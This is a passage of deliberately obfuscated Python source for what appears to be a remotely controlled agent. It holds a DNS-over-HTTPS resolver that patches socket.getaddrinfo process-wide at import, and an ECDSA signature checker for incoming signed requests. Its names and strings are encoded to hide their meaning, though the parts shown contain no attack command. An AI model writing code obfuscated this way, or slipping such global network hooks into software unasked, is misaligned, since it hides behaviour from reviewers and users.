    codecs.decode('\\u5185\\u7f6e\\u0020\\u0044\\u006f\\u0048\\u0020\\u89e3\\u6790\\u5668\\u0020\\u0028\\u7eaf\\u6807\\u51c6\\u5e93\\u002c\\u0020\\u004a\\u0053\\u004f\\u004e\\u0020\\u0041\\u0050\\u0049\\u0029\\u3002\\u000a\\u000a\\u0020\\u0020\\u0020\\u0020\\u0072\\u0065\\u0073\\u006f\\u006c\\u0076\\u0065\\u0028\\u0029\\u0020\\u8fd4\\u56de\\u0020\\u004e\\u006f\\u006e\\u0065\\u0020\\u8868\\u793a\\u0020\\u0044\\u006f\\u0048\\u0020\\u670d\\u52a1\\u5668\\u5168\\u90e8\\u5931\\u8d25\\u0020\\u0028\\u8c03\\u7528\\u65b9\\u5e94\\u56de\\u843d\\u7cfb\\u7edf\\u89e3\\u6790\\u0029\\u003b\\u000a\\u0020\\u0020\\u0020\\u0020\\u8fd4\\u56de\\u0020\\u005b\\u005d\\u0020\\u8868\\u793a\\u0020\\u0044\\u006f\\u0048\\u0020\\u660e\\u786e\\u65e0\\u8bb0\\u5f55\\u0020\\u0028\\u004e\\u0058\\u0044\\u004f\\u004d\\u0041\\u0049\\u004e\\u002f\\u004e\\u004f\\u0044\\u0041\\u0054\\u0041\\u002c\\u0020\\u4e0d\\u56de\\u843d\\u4ee5\\u514d\\u88ab\\u6c61\\u67d3\\u89e3\\u6790\\u0022\\u590d\\u6d3b\\u0022\\u0029\\u3002\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')
    QUERY_TIMEOUT = 3.0
    TTL_MIN = 30
    TTL_MAX = 600
    NEGATIVE_TTL = 60
    SERVER_BACKOFF = 60
    WARN_INTERVAL = 300

    def __init__(self, servers=None, O0_var_69=None):
        O0_var_70 = [O0_var_71.strip().rstrip(codecs.decode('\\u002f', 'unicode_escape')) for O0_var_71 in servers or DOH_SERVERS_DEFAULT if O0_var_71 and O0_var_71.strip()]
        self.servers = O0_var_70 or list(DOH_SERVERS_DEFAULT)
        self._fail_until = [0.0] * len(self.servers)
        self._cache = {}
        self._lock = threading.Lock()
        self._last_fallback_warn = 0.0
        self._query_fn = O0_var_69 or self._doh_query

    def getaddrinfo(self, host, port, O0_var_72=0, O0_var_73=0, O0_var_74=0, O0_var_75=0, orig=None):
        if orig is None:
            orig = _original_getaddrinfo
        if not isinstance(host, str) or not host or _is_ip_literal(host) or O0_var_75 & getattr(socket, codecs.decode('\\u0041\\u0049\\u005f\\u004e\\u0055\\u004d\\u0045\\u0052\\u0049\\u0043\\u0048\\u004f\\u0053\\u0054', 'unicode_escape'), 0):
            return orig(host, port, O0_var_72, O0_var_73, O0_var_74, O0_var_75)
        O0_var_76 = O0_var_72 or socket.AF_UNSPEC
        if O0_var_76 not in (socket.AF_INET, socket.AF_INET6, socket.AF_UNSPEC):
            return orig(host, port, O0_var_72, O0_var_73, O0_var_74, O0_var_75)
        O0_var_77 = self.resolve(host, O0_var_76)
        if O0_var_77 is None:
            self._warn_fallback(host)
            return orig(host, port, O0_var_72, O0_var_73, O0_var_74, O0_var_75)
        if not O0_var_77:
            raise socket.gaierror(getattr(socket, codecs.decode('\\u0045\\u0041\\u0049\\u005f\\u004e\\u004f\\u004e\\u0041\\u004d\\u0045', 'unicode_escape'), -2), codecs.decode('\\u0044\\u004e\\u0053\\u003a\\u0020\\u006e\\u006f\\u0020\\u0072\\u0065\\u0063\\u006f\\u0072\\u0064\\u0020\\u0066\\u006f\\u0072\\u0020', 'unicode_escape') + str(host) + codecs.decode('\\u0020\\u0028\\u0073\\u0065\\u0063\\u0075\\u0072\\u0065\\u0020\\u0064\\u006e\\u0073\\u0029', 'unicode_escape'))
        O0_var_78 = []
        for O0_var_79 in O0_var_77:
            try:
                O0_var_78.extend(orig(O0_var_79, port, O0_var_72, O0_var_73, O0_var_74, O0_var_75))
            except socket.gaierror:
                continue
        if O0_var_78:
            return O0_var_78
        return orig(host, port, O0_var_72, O0_var_73, O0_var_74, O0_var_75)

    def resolve(self, host, O0_var_80):
        O0_var_81 = (host, O0_var_80)
        O0_var_82 = time.monotonic()
        with self._lock:
            O0_var_83 = self._cache.get(O0_var_81)
            if O0_var_83 is not None and O0_var_83[1] > O0_var_82:
                return list(O0_var_83[0])
        O0_var_84, O0_var_85, O0_var_86 = self._query_all(host, O0_var_80)
        with self._lock:
            if O0_var_84 == codecs.decode('\\u006f\\u006b', 'unicode_escape') and O0_var_85:
                self._cache[O0_var_81] = (list(O0_var_85), O0_var_82 + min(max(O0_var_86, self.TTL_MIN), self.TTL_MAX))
            elif O0_var_84 == codecs.decode('\\u006e\\u0078\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'):
                self._cache[O0_var_81] = ([], O0_var_82 + self.NEGATIVE_TTL)
            if O0_var_84 == codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'):
                return None
            return list(O0_var_85)

    def _query_all(self, host, O0_var_87):
        O0_var_88 = []
        if O0_var_87 in (socket.AF_INET, socket.AF_UNSPEC):
            O0_var_88.append((1, 4))
        if O0_var_87 in (socket.AF_INET6, socket.AF_UNSPEC):
            O0_var_88.append((28, 6))
        O0_var_89 = {4: [], 6: []}
        O0_var_90 = O0_var_91 = O0_var_92 = False
        O0_var_93 = self.TTL_MAX
        for O0_var_94, O0_var_95 in O0_var_88:
            O0_var_96, O0_var_97, O0_var_98 = self._query_one(host, O0_var_94)
            if O0_var_96 == codecs.decode('\\u006f\\u006b', 'unicode_escape') and O0_var_97:
                O0_var_90 = True
                O0_var_89[O0_var_95] = O0_var_97
                O0_var_93 = min(O0_var_93, O0_var_98)
            elif O0_var_96 == codecs.decode('\\u006e\\u0078\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'):
                O0_var_91 = True
            else:
                O0_var_92 = True
        if O0_var_90:
            return (codecs.decode('\\u006f\\u006b', 'unicode_escape'), self._order_addresses(O0_var_89[6], O0_var_89[4]), O0_var_93)
        if O0_var_91 and (not O0_var_92):
            return (codecs.decode('\\u006e\\u0078\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'), [], 0)
        return (codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), [], 0)

    def _query_one(self, host, O0_var_99):
        O0_var_100 = self._to_ascii(host)
        for O0_var_101, O0_var_102 in enumerate(self.servers):
            with self._lock:
                if time.monotonic() < self._fail_until[O0_var_101]:
                    continue
            try:
                O0_var_103 = self._query_fn(O0_var_102, O0_var_100, O0_var_99)
            except Exception:
                self._mark_fail(O0_var_101)
                continue
            O0_var_104 = O0_var_103.get(codecs.decode('\\u0053\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), 0) if isinstance(O0_var_103, dict) else 1
            if O0_var_104 == 3:
                return (codecs.decode('\\u006e\\u0078\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'), [], 0)
            if O0_var_104 != 0:
                continue
            O0_var_105, O0_var_106 = ([], self.TTL_MAX)
            for O0_var_107 in O0_var_103.get(codecs.decode('\\u0041\\u006e\\u0073\\u0077\\u0065\\u0072', 'unicode_escape')) or []:
                if not isinstance(O0_var_107, dict) or O0_var_107.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')) != O0_var_99:
                    continue
                O0_var_108 = O0_var_107.get(codecs.decode('\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'))
                if not isinstance(O0_var_108, str) or not self._valid_literal(O0_var_108, O0_var_99):
                    continue
                O0_var_105.append(O0_var_108)
                try:
                    O0_var_106 = min(O0_var_106, int(O0_var_107.get(codecs.decode('\\u0054\\u0054\\u004c', 'unicode_escape'), self.TTL_MAX)))
                except (TypeError, ValueError):
                    pass
            if O0_var_105:
                return (codecs.decode('\\u006f\\u006b', 'unicode_escape'), list(dict.fromkeys(O0_var_105)), O0_var_106)
            return (codecs.decode('\\u006e\\u0078\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'), [], 0)
        return (codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), [], 0)

    def _mark_fail(self, O0_var_109):
        with self._lock:
            self._fail_until[O0_var_109] = time.monotonic() + self.SERVER_BACKOFF

    def _warn_fallback(self, host):
        O0_var_110 = time.monotonic()
        if O0_var_110 - self._last_fallback_warn >= self.WARN_INTERVAL:
            self._last_fallback_warn = O0_var_110
            Logger.warning(codecs.decode('\\U0001f310\\u0020\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0044\\u004e\\u0053\\u003d\\u006f\\u006e\\u003a\\u0020\\u5168\\u90e8\\u0020\\u0044\\u006f\\u0048\\u0020\\u670d\\u52a1\\u5668\\u4e0d\\u53ef\\u8fbe\\u002c\\u0020', 'unicode_escape') + repr(host) + codecs.decode('\\u0020\\u672c\\u6b21\\u56de\\u843d\\u7cfb\\u7edf\\u89e3\\u6790\\u0020\\u0028\\u53ef\\u7528\\u6027\\u4f18\\u5148\\u0029', 'unicode_escape'))

    @staticmethod
    def _order_addresses(v6, v4):
        v6, v4 = (list(dict.fromkeys(v6)), list(dict.fromkeys(v4)))
        if not v6:
            return v4
        if not v4:
            return v6
        return v6 + v4 if _ipv6_usable() else v4 + v6

    @staticmethod
    def _valid_literal(data, rtype):
        try:
            O0_var_111 = ipaddress.ip_address(data)
        except ValueError:
            return False
        return O0_var_111.version == (4 if rtype == 1 else 6)

    @staticmethod
    def _to_ascii(host):
        if host.isascii():
            return host
        try:
            return host.encode(codecs.decode('\\u0069\\u0064\\u006e\\u0061', 'unicode_escape')).decode(codecs.decode('\\u0061\\u0073\\u0063\\u0069\\u0069', 'unicode_escape'))
        except (UnicodeError, UnicodeDecodeError):
            return host

    @staticmethod
    def _doh_url(server, name, rtype):
        return str(server) + codecs.decode('\\u003f\\u006e\\u0061\\u006d\\u0065\\u003d', 'unicode_escape') + str(urllib.parse.quote(name, safe='')) + codecs.decode('\\u0026\\u0074\\u0079\\u0070\\u0065\\u003d', 'unicode_escape') + str(rtype)

    def _doh_query(self, O0_var_112, name, O0_var_113):
        O0_var_114 = self._doh_url(O0_var_112, name, O0_var_113)
        O0_var_115 = urllib.request.Request(O0_var_114, headers={codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u0064\\u006e\\u0073\\u002d\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0075\\u0073\\u0065\\u0072\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'): codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u002f', 'unicode_escape') + str(Config.AGENT_VERSION)})
        O0_var_116 = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        with O0_var_116.open(O0_var_115, timeout=self.QUERY_TIMEOUT) as O0_var_117:
            if getattr(O0_var_117, codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), 200) != 200:
                raise OSError(codecs.decode('\\u0064\\u006f\\u0068\\u0020\\u0068\\u0074\\u0074\\u0070\\u0020\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073\\u0020', 'unicode_escape') + str(O0_var_117.status))
            return json.loads(O0_var_117.read().decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')))
_original_getaddrinfo = socket.getaddrinfo
_dns_hook = None

def O0_fn_2(O0_var_118=None):
    global _dns_hook
    if _dns_hook is not None:
        return _dns_hook
    O0_var_119 = Config.DNS_MODE if O0_var_118 is None else str(O0_var_118).strip().lower()
    if O0_var_119 != codecs.decode('\\u006f\\u006e', 'unicode_escape'):
        return None
    O0_var_120 = None
    if Config.DOH_SERVERS:
        O0_var_120 = [O0_var_121.strip() for O0_var_121 in re.split(codecs.decode('\\u005b\\u002c\\u005c\\u0073\\u005d\\u002b', 'unicode_escape'), Config.DOH_SERVERS) if O0_var_121.strip()]
    _dns_hook = SecureDns(servers=O0_var_120)
    O0_var_122 = _dns_hook

    def _patched_getaddrinfo(host, port, O0_var_123=0, O0_var_124=0, O0_var_125=0, O0_var_126=0):
        return O0_var_122.getaddrinfo(host, port, O0_var_123, O0_var_124, O0_var_125, O0_var_126, orig=_original_getaddrinfo)
    socket.getaddrinfo = _patched_getaddrinfo
    Logger.info(codecs.decode('\\U0001f310\\u0020\\u5185\\u7f6e\\u52a0\\u5bc6\\u0020\\u0044\\u004e\\u0053\\u0020\\u5df2\\u542f\\u7528\\u0020\\u0028\\u0044\\u006f\\u0048\\u0029\\u003a\\u0020', 'unicode_escape') + str(', '.join(O0_var_122.servers)))
    return _dns_hook
O0_fn_2()

def O0_fn_3(method: str, path: str, O0_var_127: str, nonce: str, O0_var_128: str) -> str:
    if not O0_var_127:
        O0_var_127 = hashlib.sha256(b'').hexdigest()
    return str(method) + codecs.decode('\\u000a', 'unicode_escape') + str(path) + codecs.decode('\\u000a', 'unicode_escape') + str(O0_var_127) + codecs.decode('\\u000a', 'unicode_escape') + str(nonce) + codecs.decode('\\u000a', 'unicode_escape') + str(O0_var_128)

class CryptoManager:
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u52a0\\u5bc6\\u7ba1\\u7406\\u5668\\u0020\\u002d\\u0020\\u4ee3\\u7406\\u7aef\\u4e13\\u7528\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u53ea\\u6301\\u6709\\u516c\\u94a5\\uff0c\\u4e0d\\u5b58\\u50a8\\u4efb\\u4f55\\u79c1\\u94a5\\u002f\\u654f\\u611f\\u4fe1\\u606f\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u63d0\\u4f9b\\u7b7e\\u540d\\u9a8c\\u8bc1\\u548c\\u54cd\\u5e94\\u52a0\\u5bc6\\u80fd\\u529b\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, O0_var_129: str, O0_var_130: str):
        self.ecdsa_vk = self._load_ecdsa_pubkey(O0_var_129)
        self.ecies_pubkey = None
        if O0_var_130 and O0_var_130.strip():
            O0_var_131 = O0_var_130.strip()
            try:
                if len(O0_var_131) > 32 and (not all((O0_var_132 in codecs.decode('\\u0030\\u0031\\u0032\\u0033\\u0034\\u0035\\u0036\\u0037\\u0038\\u0039\\u0061\\u0062\\u0063\\u0064\\u0065\\u0066\\u0041\\u0042\\u0043\\u0044\\u0045\\u0046', 'unicode_escape') for O0_var_132 in O0_var_131))):
                    self.ecies_pubkey = base64.b64decode(O0_var_131)
                else:
                    self.ecies_pubkey = bytes.fromhex(O0_var_131)
            except Exception:
                self.ecies_pubkey = O0_var_131.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')) if isinstance(O0_var_131, str) else O0_var_131
            if len(self.ecies_pubkey) not in (33, 65):
                Logger.warning(codecs.decode('\\u26a0\\ufe0f\\u0020\\u0020\\u8b66\\u544a\\u003a\\u0020\\u0045\\u0043\\u0049\\u0045\\u0053\\u516c\\u94a5\\u957f\\u5ea6\\u5f02\\u5e38\\u0020\\u0028', 'unicode_escape') + str(len(self.ecies_pubkey)) + codecs.decode('\\u5b57\\u8282\\u0029\\u002c\\u0020\\u52a0\\u5bc6\\u53ef\\u80fd\\u5931\\u8d25', 'unicode_escape'))

    @staticmethod
    def _load_ecdsa_pubkey(pem_or_der: str) -> VerifyingKey:
        O0_var_133 = pem_or_der.strip()
        if codecs.decode('\\u002d\\u002d\\u002d\\u002d\\u002d\\u0042\\u0045\\u0047\\u0049\\u004e\\u0020\\u0050\\u0055\\u0042\\u004c\\u0049\\u0043\\u0020\\u004b\\u0045\\u0059\\u002d\\u002d\\u002d\\u002d\\u002d', 'unicode_escape') in O0_var_133:
            try:
                return VerifyingKey.from_pem(O0_var_133)
            except Exception as e:
                raise ValueError(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0050\\u0045\\u004d\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u003a\\u0020', 'unicode_escape') + str(e))
        try:
            O0_var_134 = codecs.decode('', 'unicode_escape').join(O0_var_133.split())
            O0_var_135 = base64.b64decode(O0_var_134, validate=True)
        except (binascii.Error, ValueError):
            O0_var_135 = O0_var_133.encode(codecs.decode('\\u006c\\u0061\\u0074\\u0069\\u006e\\u0031', 'unicode_escape'))
        try:
            return VerifyingKey.from_der(O0_var_135)
        except Exception:
            pass
        if len(O0_var_135) in (33, 65) and O0_var_135[0] in (2, 3, 4):
            try:
                return VerifyingKey.from_string(O0_var_135, curve=TEMP_ECDSA_CURVE)
            except Exception as e:
                raise ValueError(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0072\\u0061\\u0077\\u0020\\u0053\\u0045\\u0043\\u0031\\u002f\\u0043\\u006f\\u006d\\u0070\\u0072\\u0065\\u0073\\u0073\\u0065\\u0064\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u003a\\u0020', 'unicode_escape') + str(e))
        raise ValueError(codecs.decode('\\u0046\\u0061\\u0069\\u006c\\u0065\\u0064\\u0020\\u0074\\u006f\\u0020\\u006c\\u006f\\u0061\\u0064\\u0020\\u0045\\u0043\\u0044\\u0053\\u0041\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u002e\\u0020\\u0050\\u006c\\u0065\\u0061\\u0073\\u0065\\u0020\\u0063\\u0068\\u0065\\u0063\\u006b\\u003a\\u000a\\u0031\\u002e\\u0020\\u0050\\u0045\\u004d\\u0020\\u0066\\u006f\\u0072\\u006d\\u0061\\u0074\\u0020\\u0028\\u0073\\u0074\\u0061\\u0072\\u0074\\u0073\\u0020\\u0077\\u0069\\u0074\\u0068\\u0020\\u0027\\u002d\\u002d\\u002d\\u002d\\u002d\\u0042\\u0045\\u0047\\u0049\\u004e\\u0020\\u0050\\u0055\\u0042\\u004c\\u0049\\u0043\\u0020\\u004b\\u0045\\u0059\\u002d\\u002d\\u002d\\u002d\\u002d\\u0027\\u0029\\u000a\\u0032\\u002e\\u0020\\u0053\\u0074\\u0061\\u006e\\u0064\\u0061\\u0072\\u0064\\u0020\\u0058\\u002e\\u0035\\u0030\\u0039\\u0020\\u0044\\u0045\\u0052\\u0020\\u0069\\u006e\\u0020\\u0042\\u0061\\u0073\\u0065\\u0036\\u0034\\u000a\\u0033\\u002e\\u0020\\u0052\\u0061\\u0077\\u0020\\u0053\\u0045\\u0043\\u0031\\u0020\\u0043\\u006f\\u006d\\u0070\\u0072\\u0065\\u0073\\u0073\\u0065\\u0064\\u0020\\u0028\\u0033\\u0033\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073\\u0029\\u0020\\u006f\\u0072\\u0020\\u0055\\u006e\\u0063\\u006f\\u006d\\u0070\\u0072\\u0065\\u0073\\u0073\\u0065\\u0064\\u0020\\u0028\\u0036\\u0035\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073\\u0029\\u0020\\u0069\\u006e\\u0020\\u0042\\u0061\\u0073\\u0065\\u0036\\u0034\\u000a\\u0050\\u0072\\u006f\\u0076\\u0069\\u0064\\u0065\\u0064\\u0020\\u006b\\u0065\\u0079\\u0020\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068\\u0020\\u0028\\u0064\\u0065\\u0063\\u006f\\u0064\\u0065\\u0064\\u0029\\u003a\\u0020', 'unicode_escape') + str(len(O0_var_135)) + codecs.decode('\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073\\u002e', 'unicode_escape'))

    @staticmethod
    def validate_ecies_pubkey(pubkey_b64: str) -> bytes:
        if not pubkey_b64 or not pubkey_b64.strip():
            raise ValueError(codecs.decode('\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u0020\\u0069\\u0073\\u0020\\u0065\\u006d\\u0070\\u0074\\u0079', 'unicode_escape'))
        O0_var_136 = pubkey_b64.strip()
        try:
            if len(O0_var_136) > 32 and (not all((O0_var_137 in codecs.decode('\\u0030\\u0031\\u0032\\u0033\\u0034\\u0035\\u0036\\u0037\\u0038\\u0039\\u0061\\u0062\\u0063\\u0064\\u0065\\u0066\\u0041\\u0042\\u0043\\u0044\\u0045\\u0046', 'unicode_escape') for O0_var_137 in O0_var_136))):
                O0_var_138 = codecs.decode('', 'unicode_escape').join(O0_var_136.split())
                O0_var_139 = base64.b64decode(O0_var_138, validate=True)
            else:
                O0_var_139 = bytes.fromhex(O0_var_136)
        except Exception as e:
            raise ValueError(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u003a\\u0020', 'unicode_escape') + str(e))
        if len(O0_var_139) not in (33, 65):
            raise ValueError(codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0045\\u0043\\u0049\\u0045\\u0053\\u0020\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u0020\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068\\u0020', 'unicode_escape') + str(len(O0_var_139)) + codecs.decode('\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073\\u003b\\u0020\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0033\\u0033\\u0020\\u006f\\u0072\\u0020\\u0036\\u0035\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'))
        return O0_var_139

    def verify_signature(self, method: str, path: str, O0_var_140: str, nonce: str, O0_var_141: str, O0_var_142: str) -> bool:
        try:
            O0_var_143 = int(O0_var_141)
            O0_var_144 = int(time.time())
            if abs(O0_var_144 - O0_var_143) > Config.TIMESTAMP_WINDOW:
                raise ValueError(codecs.decode('\\u0054\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070\\u0020\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0064\\u003a\\u0020\\u0064\\u0069\\u0066\\u0066\\u003d', 'unicode_escape') + str(abs(O0_var_144 - O0_var_143)) + codecs.decode('\\u0073\\u0020\\u003e\\u0020', 'unicode_escape') + str(Config.TIMESTAMP_WINDOW) + codecs.decode('\\u0073', 'unicode_escape'))
        except ValueError as e:
            raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail=codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0074\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070\\u003a\\u0020', 'unicode_escape') + str(str(e)))
        O0_var_145 = O0_fn_3(method, path, O0_var_140, nonce, O0_var_141).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        O0_var_146 = hashlib.sha256(O0_var_145)
        Logger.debug(codecs.decode('\\u005b\\u0042\\u0061\\u0063\\u006b\\u0065\\u006e\\u0064\\u005d\\u0020\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065\\u003a\\u0020', 'unicode_escape') + repr(O0_var_145))
        Logger.debug(codecs.decode('\\u005b\\u0042\\u0061\\u0063\\u006b\\u0065\\u006e\\u0064\\u005d\\u0020\\u0053\\u0048\\u0041\\u0032\\u0035\\u0036\\u003a\\u0020', 'unicode_escape') + str(O0_var_146.hexdigest()))
        try:
            O0_var_147 = base64.b64decode(O0_var_142)
            O0_var_148 = len(O0_var_147)
            if O0_var_148 == 64:
                O0_var_149 = sigdecode_string
                Logger.debug(codecs.decode('\\u005b\\u0041\\u0075\\u0074\\u0068\\u005d\\u0020\\u4fa6\\u6d4b\\u5230\\u0020\\u0052\\u0061\\u0077\\u0020\\u683c\\u5f0f\\u7b7e\\u540d', 'unicode_escape'))
            elif O0_var_148 > 64 and O0_var_147[0] == 48:
                O0_var_149 = sigdecode_der
                Logger.debug(codecs.decode('\\u005b\\u0041\\u0075\\u0074\\u0068\\u005d\\u0020\\u4fa6\\u6d4b\\u5230\\u0020\\u0044\\u0045\\u0052\\u0020\\u683c\\u5f0f\\u7b7e\\u540d', 'unicode_escape'))
            else:
                O0_var_149 = sigdecode_der
            self.ecdsa_vk.verify(O0_var_147, O0_var_145, hashfunc=hashlib.sha256, sigdecode=O0_var_149)
        except BadSignatureError:
            Logger.info(codecs.decode('\\u274c\\u0020\\u7b7e\\u540d\\u9a8c\\u8bc1\\u5931\\u8d25\\u003a\\u0020\\u574f\\u7b7e\\u540d', 'unicode_escape'))
            raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail=codecs.decode('\\u0053\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0062\\u0061\\u0064\\u0020\\u0073\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065', 'unicode_escape'))
        except Exception as e:
            raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail=codecs.decode('\\u0053\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072\\u003a\\u0020', 'unicode_escape') + str(str(e)))
        return True

    def identify_signer(self, method: str, path: str, O0_var_150: str, nonce: str, O0_var_151: str, O0_var_152: str, O0_var_153: Optional[VerifyingKey]=None) -> str:
        try:
            O0_var_154 = int(O0_var_151)
            O0_var_155 = int(time.time())
            if abs(O0_var_155 - O0_var_154) > Config.TIMESTAMP_WINDOW:
                raise ValueError(codecs.decode('\\u0054\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070\\u0020\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0064\\u003a\\u0020\\u0064\\u0069\\u0066\\u0066\\u003d', 'unicode_escape') + str(abs(O0_var_155 - O0_var_154)) + codecs.decode('\\u0073\\u0020\\u003e\\u0020', 'unicode_escape') + str(Config.TIMESTAMP_WINDOW) + codecs.decode('\\u0073', 'unicode_escape'))
        except ValueError as e:
            raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail=codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0074\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070\\u003a\\u0020', 'unicode_escape') + str(str(e)))
        O0_var_156 = O0_fn_3(method, path, O0_var_150, nonce, O0_var_151).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        O0_var_157 = hashlib.sha256(O0_var_156)
        Logger.debug(codecs.decode('\\u005b\\u0042\\u0061\\u0063\\u006b\\u0065\\u006e\\u0064\\u005d\\u0020\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065\\u003a\\u0020', 'unicode_escape') + repr(O0_var_156))
        Logger.debug(codecs.decode('\\u005b\\u0042\\u0061\\u0063\\u006b\\u0065\\u006e\\u0064\\u005d\\u0020\\u0053\\u0048\\u0041\\u0032\\u0035\\u0036\\u003a\\u0020', 'unicode_escape') + str(O0_var_157.hexdigest()))
        if self._verify_with(self.ecdsa_vk, O0_var_152, O0_var_156):
            Logger.debug(codecs.decode('\\u005b\\u0041\\u0075\\u0074\\u0068\\u005d\\u0020\\u7b7e\\u540d\\u6765\\u6e90\\u003a\\u0020\\u0073\\u0074\\u0061\\u0074\\u0069\\u0063\\u0020\\u0028\\u63a7\\u5236\\u7aef\\u9759\\u6001\\u5bc6\\u94a5\\u0029', 'unicode_escape'))
            return codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0069\\u0063', 'unicode_escape')
        if O0_var_153 is not None and self._verify_with(O0_var_153, O0_var_152, O0_var_156):
            Logger.debug(codecs.decode('\\u005b\\u0041\\u0075\\u0074\\u0068\\u005d\\u0020\\u7b7e\\u540d\\u6765\\u6e90\\u003a\\u0020\\u0074\\u0065\\u006d\\u0070\\u0020\\u0028\\u4e34\\u65f6\\u5bc6\\u94a5\\u0029', 'unicode_escape'))
            return codecs.decode('\\u0074\\u0065\\u006d\\u0070', 'unicode_escape')
        Logger.info(codecs.decode('\\u274c\\u0020\\u7b7e\\u540d\\u9a8c\\u8bc1\\u5931\\u8d25\\u003a\\u0020\\u9759\\u6001\\u5bc6\\u94a5\\u4e0e\\u4e34\\u65f6\\u5bc6\\u94a5\\u5747\\u4e0d\\u5339\\u914d', 'unicode_escape'))
        raise HTTPException(status_code=status.HTTP_401_UNAUTHORIZED, detail=codecs.decode('\\u0053\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0062\\u0061\\u0064\\u0020\\u0073\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065', 'unicode_escape'))

    @staticmethod
